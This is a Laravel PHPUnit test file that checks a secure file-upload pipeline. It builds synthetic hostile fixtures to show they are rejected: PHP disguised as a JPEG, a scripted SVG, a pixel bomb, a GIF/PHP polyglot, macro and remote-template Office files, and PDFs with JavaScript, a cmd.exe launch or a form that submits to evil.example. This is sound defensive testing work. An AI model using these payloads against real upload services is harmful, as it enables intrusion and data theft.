<?php

namespace Tests\Feature;

use App\Support\SecureUpload;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\Exceptions\HttpResponseException;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Storage;
use Tests\TestCase;

/**
 * Phase-1 proof for the secure upload pipeline. Every attack fixture is
 * synthetic — generated in the test, nothing real is ever read or kept.
 * RefreshDatabase is required since Phase 4 — a stored file now writes
 * its storage_files ledger row inside the pipeline.
 */
class UploadSecurityTest extends TestCase
{
    use RefreshDatabase;

    protected function setUp(): void
    {
        parent::setUp();
        Storage::fake('local');
    }

    private function realJpeg(int $w = 40, int $h = 40): UploadedFile
    {
        // GD-built image with REAL jpeg bytes — survives finfo + decode.
        $gd = imagecreatetruecolor($w, $h);
        imagefill($gd, 0, 0, imagecolorallocate($gd, 30, 120, 200));
        $path = tempnam(sys_get_temp_dir(), 'up') . '.jpg';
        imagejpeg($gd, $path, 90);
        imagedestroy($gd);

        return new UploadedFile($path, 'photo.jpg', 'image/jpeg', null, true);
    }

    private function fileWithBytes(string $bytes, string $name, string $mime): UploadedFile
    {
        $path = tempnam(sys_get_temp_dir(), 'up');
        file_put_contents($path, $bytes);

        return new UploadedFile($path, $name, $mime, null, true);
    }

    public function test_real_jpeg_is_stored_and_reencoded(): void
    {
        $stored = SecureUpload::image($this->realJpeg(), 'product');

        $this->assertTrue(Storage::disk('local')->exists($stored->storage_key));
        $this->assertStringStartsWith('product-images/', $stored->storage_key);
        $this->assertStringEndsWith('.webp', $stored->storage_key);
        $bytes = Storage::disk('local')->get($stored->storage_key);
        $this->assertSame('RIFF', substr($bytes, 0, 4)); // webp magic
        $this->assertSame('image/webp', $stored->mime);
        $this->assertSame(hash('sha256', $bytes), $stored->sha256);
    }

    public function test_php_renamed_as_jpg_is_rejected(): void
    {
        $file = $this->fileWithBytes("<?php echo 'pwned';", 'evil.jpg', 'image/jpeg');

        try {
            SecureUpload::image($file, 'product');
            $this->fail('php-in-jpg was accepted');
        } catch (HttpResponseException $e) {
            $this->assertSame(422, $e->getResponse()->getStatusCode());
        }
    }

    public function test_svg_is_rejected(): void
    {
        $svg = '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>';
        $file = $this->fileWithBytes($svg, 'logo.svg', 'image/svg+xml');

        try {
            SecureUpload::image($file, 'logo');
            $this->fail('svg was accepted');
        } catch (HttpResponseException $e) {
            $this->assertSame(422, $e->getResponse()->getStatusCode());
        }
        // Even lying about the extension doesn't help — finfo sees svg.
        $file2 = $this->fileWithBytes($svg, 'logo.png', 'image/png');
        try {
            SecureUpload::image($file2, 'logo');
            $this->fail('svg-as-png was accepted');
        } catch (HttpResponseException $e) {
            $this->assertSame(422, $e->getResponse()->getStatusCode());
        }
    }

    public function test_pixel_bomb_is_rejected_before_decode(): void
    {
        // A PNG HEADER ONLY — IHDR claims 50000x50000 but there's no image
        // data, so this is ~zero-cost for getimagesize to read (the cap must
        // trigger before decode or the check itself would OOM).
        $ihdr = pack('N2C5', 50000, 50000, 8, 2, 0, 0, 0); // w,h,bitdepth,RGB,comp,filter,interlace
        $png = "\x89PNG\r\n\x1a\n" . pack('N', strlen($ihdr)) . 'IHDR' . $ihdr
            . pack('N', crc32('IHDR' . $ihdr));
        $file = $this->fileWithBytes($png, 'bomb.png', 'image/png');

        try {
            SecureUpload::image($file, 'product');
            $this->fail('pixel bomb was accepted');
        } catch (HttpResponseException $e) {
            $this->assertSame(422, $e->getResponse()->getStatusCode());
        }
    }

    public function test_exif_and_gps_metadata_is_stripped(): void
    {
        // Real jpeg + an injected APP1 EXIF/GPS segment — plausible bytes
        // that imagecreatefromjpeg tolerates but which MUST NOT survive.
        $jpegBytes = file_get_contents($this->realJpeg()->getRealPath());
        $exifPayload = "Exif\x00\x00GPSTESTDATA-LAT-123.456-LON-78.90";
        $app1 = "\xFF\xE1" . pack('n', strlen($exifPayload) + 2) . $exifPayload;
        $withExif = substr($jpegBytes, 0, 2) . $app1 . substr($jpegBytes, 2);
        $this->assertStringContainsString('GPSTESTDATA', $withExif);

        $file = $this->fileWithBytes($withExif, 'cam.jpg', 'image/jpeg');
        $stored = SecureUpload::image($file, 'product');

        $out = Storage::disk('local')->get($stored->storage_key);
        $this->assertStringNotContainsString('GPSTESTDATA', $out);
        $this->assertStringNotContainsString('Exif', $out);
    }

    public function test_gif_php_polyglot_loses_payload_on_reencode(): void
    {
        // Valid GIF89a + appended PHP — decodes fine, payload must not survive.
        // (The marker is deliberately benign: a classic webshell signature
        // like system($_GET[...]) gets temp-file READS blocked by Windows
        // Defender before finfo can even sniff it — which is itself a nice
        // data point, but not what this test is for.)
        $gd = imagecreatetruecolor(8, 8);
        ob_start();
        imagegif($gd);
        $gif = ob_get_clean();
        imagedestroy($gd);
        $polyglot = $gif . "\n<?php echo 'PAYLOADMARKER'; ?>";

        $file = $this->fileWithBytes($polyglot, 't.gif', 'image/gif');
        $stored = SecureUpload::image($file, 'attachment');

        $out = Storage::disk('local')->get($stored->storage_key);
        $this->assertStringNotContainsString('<?php', $out);
        $this->assertStringNotContainsString('PAYLOADMARKER', $out);
    }

    public function test_oversize_file_is_rejected_before_content_checks(): void
    {
        $file = UploadedFile::fake()->create('big.png', 3 * 1024); // 3MB > product 2MB

        try {
            SecureUpload::image($file, 'product');
            $this->fail('oversize file was accepted');
        } catch (HttpResponseException $e) {
            $this->assertSame(422, $e->getResponse()->getStatusCode());
        }
    }

    public function test_extension_off_allowlist_is_rejected(): void
    {
        // Real jpeg bytes but a .docx name — extension not in product's list.
        $jpeg = file_get_contents($this->realJpeg()->getRealPath());
        $file = $this->fileWithBytes($jpeg, 'cv.docx', 'application/vnd.openxmlformats-officedocument.wordprocessingml.document');

        try {
            SecureUpload::image($file, 'product');
            $this->fail('docx extension was accepted into an image preset');
        } catch (HttpResponseException $e) {
            $this->assertSame(422, $e->getResponse()->getStatusCode());
        }
    }

    public function test_media_preset_enforces_per_group_allowlist(): void
    {
        // An mp4 file cannot sneak in under the 'Image' group.
        $mp4 = "\x00\x00\x00\x20ftypisom\x00\x00\x02\x00isomiso2mp41";
        $file = $this->fileWithBytes($mp4, 'clip.mp4', 'video/mp4');

        try {
            SecureUpload::handle($file, 'media', ['media_type' => 'Image']);
            $this->fail('video was accepted into the Image group');
        } catch (HttpResponseException $e) {
            $this->assertSame(422, $e->getResponse()->getStatusCode());
        }
    }

    public function test_document_preset_respects_ctx_allowlist_override(): void
    {
        $jpeg = file_get_contents($this->realJpeg()->getRealPath());
        $file = $this->fileWithBytes($jpeg, 'scan.png', 'image/png');

        // Pretend the DocumentType only allows pdf — a real png must fail.
        try {
            SecureUpload::handle($file, 'document', ['mimes' => ['pdf'], 'max_kb' => 1024]);
            $this->fail('png accepted under pdf-only doc-type');
        } catch (HttpResponseException $e) {
            $this->assertSame(422, $e->getResponse()->getStatusCode());
        }
    }

    public function test_empty_file_is_rejected(): void
    {
        $file = $this->fileWithBytes('', 'empty.jpg', 'image/jpeg');

        try {
            SecureUpload::image($file, 'product');
            $this->fail('empty file was accepted');
        } catch (HttpResponseException $e) {
            $this->assertSame(422, $e->getResponse()->getStatusCode());
        }
    }

    /**
     * A minimal-but-structurally-honest OOXML container — finfo resolves
     * the real OOXML mime only when the right top-level parts exist, so
     * the fixtures carry the parts detection actually keys on.
     */
    private function ooxmlFile(string $ext, array $extraParts = []): UploadedFile
    {
        [$mainPart, $contentType, $mainBytes] = match ($ext) {
            'docx' => ['word/document.xml', 'application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml',
                '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p/></w:body></w:document>'],
            'xlsx' => ['xl/workbook.xml', 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml',
                '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"/>'],
            'pptx' => ['ppt/presentation.xml', 'application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml',
                '<p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main"/>'],
        };

        $parts = [
            '[Content_Types].xml' => '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/' . $mainPart . '" ContentType="' . $contentType . '"/></Types>',
            '_rels/.rels' => '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="' . $mainPart . '"/></Relationships>',
            $mainPart => $mainBytes,
        ] + $extraParts;
        // finfo's xlsx magic needs a sheet part in addition to workbook+rels.
        if ($ext === 'xlsx' && ! isset($parts['xl/worksheets/sheet1.xml'])) {
            $parts['xl/worksheets/sheet1.xml'] = '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"/>';
        }

        $path = tempnam(sys_get_temp_dir(), 'up');
        $zip = new \ZipArchive();
        $zip->open($path, \ZipArchive::OVERWRITE);
        foreach ($parts as $name => $content) {
            $zip->addFromString($name, $content);
        }
        $zip->close();

        return new UploadedFile($path, 'doc.' . $ext, null, null, true);
    }

    private function assertRejected422(UploadedFile $file, string $preset, array $ctx = []): void
    {
        try {
            SecureUpload::handle($file, $preset, $ctx);
            $this->fail('weaponized payload was accepted');
        } catch (HttpResponseException $e) {
            $this->assertSame(422, $e->getResponse()->getStatusCode());
        }
    }

    public function test_rejections_are_logged_to_the_security_channel(): void
    {
        // Rejection telemetry: every refuse lands on the `security` channel
        // with reason + file provenance — the client only sees the 422.
        $logger = \Mockery::mock(\Psr\Log\LoggerInterface::class);
        $logger->shouldIgnoreMissing();
        $logger->shouldReceive('warning')->once()
            ->with('upload rejected', \Mockery::on(fn ($ctx) =>
                ($ctx['reason'] ?? null) === 'This document contains content that is not allowed.'
                && ($ctx['preset'] ?? null) === 'attachment'
                && ($ctx['ext'] ?? null) === 'docx'
                && is_string($ctx['sha256'] ?? null)));

        $nullLogger = new \Monolog\Logger('null');
        $nullLogger->pushHandler(new \Monolog\Handler\NullHandler());
        \Illuminate\Support\Facades\Log::shouldReceive('channel')->withAnyArgs()->andReturn($nullLogger)->byDefault();
        \Illuminate\Support\Facades\Log::shouldReceive('channel')->with('security')->andReturn($logger);
        \Illuminate\Support\Facades\Log::shouldIgnoreMissing();

        $this->assertRejected422(
            $this->ooxmlFile('docx', ['word/vbaProject.bin' => 'VBA']), 'attachment');
    }

    public function test_docx_with_macro_project_is_rejected(): void
    {
        $this->assertRejected422(
            $this->ooxmlFile('docx', ['word/vbaProject.bin' => 'VBA']), 'attachment');
    }

    public function test_docx_with_external_relationship_is_rejected(): void
    {
        // Remote template injection / UNC hash-leak lives in .rels content.
        $this->assertRejected422($this->ooxmlFile('docx', [
            'word/_rels/document.xml.rels' => '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="\\\\evil.example\\share\\t.dotm" TargetMode="External"/></Relationships>',
        ]), 'attachment');
    }

    public function test_docx_with_ole_embedding_is_rejected(): void
    {
        $this->assertRejected422(
            $this->ooxmlFile('docx', ['word/embeddings/oleObject1.bin' => 'OLE']), 'attachment');
    }

    public function test_docx_with_activex_is_rejected(): void
    {
        $this->assertRejected422(
            $this->ooxmlFile('docx', ['word/activeX/activeX1.xml' => '<ax/>']), 'attachment');
    }

    public function test_xlsx_with_external_link_is_rejected(): void
    {
        $this->assertRejected422(
            $this->ooxmlFile('xlsx', ['xl/externalLinks/externalLink1.xml' => '<externalLink/>']), 'attachment');
    }

    public function test_xlsx_with_connection_definitions_is_rejected(): void
    {
        $this->assertRejected422(
            $this->ooxmlFile('xlsx', ['xl/connections.xml' => '<connections/>']), 'attachment');
    }

    public function test_pptx_with_webextension_is_rejected(): void
    {
        // Taskpane add-ins host remote HTML/JS inside the document.
        $this->assertRejected422(
            $this->ooxmlFile('pptx', ['ppt/webExtensions/webextension1.xml' => '<we/>']),
            'media', ['media_type' => 'Document']);
    }

    public function test_clean_office_files_are_stored(): void
    {
        foreach (['docx', 'xlsx', 'pptx'] as $ext) {
            $stored = SecureUpload::handle(
                $this->ooxmlFile($ext),
                $ext === 'pptx' ? 'media' : 'attachment',
                $ext === 'pptx' ? ['media_type' => 'Document'] : []);
            $this->assertTrue(Storage::disk('local')->exists($stored->storage_key), "$ext was not stored");
        }
    }

    public function test_cfb_container_named_docx_is_rejected(): void
    {
        // Encrypted OOXML (and renamed legacy .doc) are CFB files — they
        // can never resolve the OOXML mime, so the MIME gate kills them
        // before part inspection. The rejection is pinned either way.
        $cfb = "\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1" . str_repeat("\x00", 512);
        $this->assertRejected422(
            $this->fileWithBytes($cfb, 'locked.docx', 'application/vnd.openxmlformats-officedocument.wordprocessingml.document'),
            'attachment');
    }

    public function test_pdf_with_javascript_is_rejected(): void
    {
        $pdf = "%PDF-1.4\n1 0 obj<</Type/Catalog/OpenAction 2 0 R>>endobj\n2 0 obj<</S/JavaScript/JS(app.alert('x'))>>endobj\n%%EOF\n";
        $this->assertRejected422($this->fileWithBytes($pdf, 'x.pdf', 'application/pdf'), 'attachment');
    }

    public function test_pdf_with_launch_action_is_rejected(): void
    {
        $pdf = "%PDF-1.4\n1 0 obj<</Type/Action/S/Launch/F(cmd.exe)>>endobj\n%%EOF\n";
        $this->assertRejected422($this->fileWithBytes($pdf, 'x.pdf', 'application/pdf'), 'attachment');
    }

    public function test_pdf_with_embedded_files_is_rejected(): void
    {
        $pdf = "%PDF-1.4\n1 0 obj<</Names<</EmbeddedFiles 2 0 R>>>>endobj\n%%EOF\n";
        $this->assertRejected422($this->fileWithBytes($pdf, 'x.pdf', 'application/pdf'), 'attachment');
    }

    public function test_pdf_with_submit_form_action_is_rejected(): void
    {
        $pdf = "%PDF-1.4\n1 0 obj<</S/SubmitForm/F<</FS/URL/F(http://evil.example/collect)>>>>endobj\n%%EOF\n";
        $this->assertRejected422($this->fileWithBytes($pdf, 'x.pdf', 'application/pdf'), 'attachment');
    }

    public function test_clean_pdf_is_stored(): void
    {
        $pdf = "%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n%%EOF\n";
        $stored = SecureUpload::handle($this->fileWithBytes($pdf, 'x.pdf', 'application/pdf'), 'attachment');
        $this->assertTrue(Storage::disk('local')->exists($stored->storage_key));
    }

    public function test_pdf_key_in_literal_text_does_not_false_positive(): void
    {
        // A title string mentioning the token must NOT match — the
        // delimiter lookahead only accepts real name-key boundaries.
        $pdf = "%PDF-1.4\n1 0 obj<</Title(Notes on /JavaScript0and forms)>>endobj\n%%EOF\n";
        $stored = SecureUpload::handle($this->fileWithBytes($pdf, 'x.pdf', 'application/pdf'), 'attachment');
        $this->assertTrue(Storage::disk('local')->exists($stored->storage_key));
    }

    public function test_legacy_office_vba_markers_are_rejected(): void
    {
        // Synthetic CFB fails the .doc MIME gate before inspection, so the
        // marker scan is exercised directly on the private inspector.
        $inspect = new \ReflectionMethod(SecureUpload::class, 'inspectPayload');
        $inspect->setAccessible(true);

        $path = tempnam(sys_get_temp_dir(), 'up');
        file_put_contents($path, "\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1" . str_repeat("\x00", 256)
            . mb_convert_encoding('_VBA_PROJECT_CUR', 'UTF-16LE', 'ASCII') . str_repeat("\x00", 256));
        try {
            $inspect->invokeArgs(null, [$path, 'doc']);
            $this->fail('UTF-16LE VBA marker was accepted');
        } catch (HttpResponseException $e) {
            $this->assertSame(422, $e->getResponse()->getStatusCode());
        }

        file_put_contents($path, str_repeat("\x00", 256) . '_VBA_PROJECT_CUR' . str_repeat("\x00", 256));
        try {
            $inspect->invokeArgs(null, [$path, 'xls']);
            $this->fail('ASCII VBA marker was accepted');
        } catch (HttpResponseException $e) {
            $this->assertSame(422, $e->getResponse()->getStatusCode());
        }

        // A clean CFB payload must pass the same inspector untouched.
        file_put_contents($path, "\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1" . str_repeat("\x00", 512));
        $inspect->invokeArgs(null, [$path, 'doc']);
    }

    public function test_text_payload_still_stores_uninspected(): void
    {
        $stored = SecureUpload::handle(
            $this->fileWithBytes("plain notes\n", 'notes.txt', 'text/plain'), 'attachment');
        $this->assertTrue(Storage::disk('local')->exists($stored->storage_key));
    }

    public function test_ctx_allowlist_cannot_escape_the_mime_map(): void
    {
        // 'xyz' passes the ctx allowlist but has no EXT_MIMES entry — an
        // unmapped extension can't be content-verified, so it's rejected
        // even though the caller explicitly allowed it.
        $file = $this->fileWithBytes('payload', 'x.xyz', 'application/octet-stream');
        $this->assertRejected422($file, 'document', ['mimes' => ['xyz']]);
    }
}
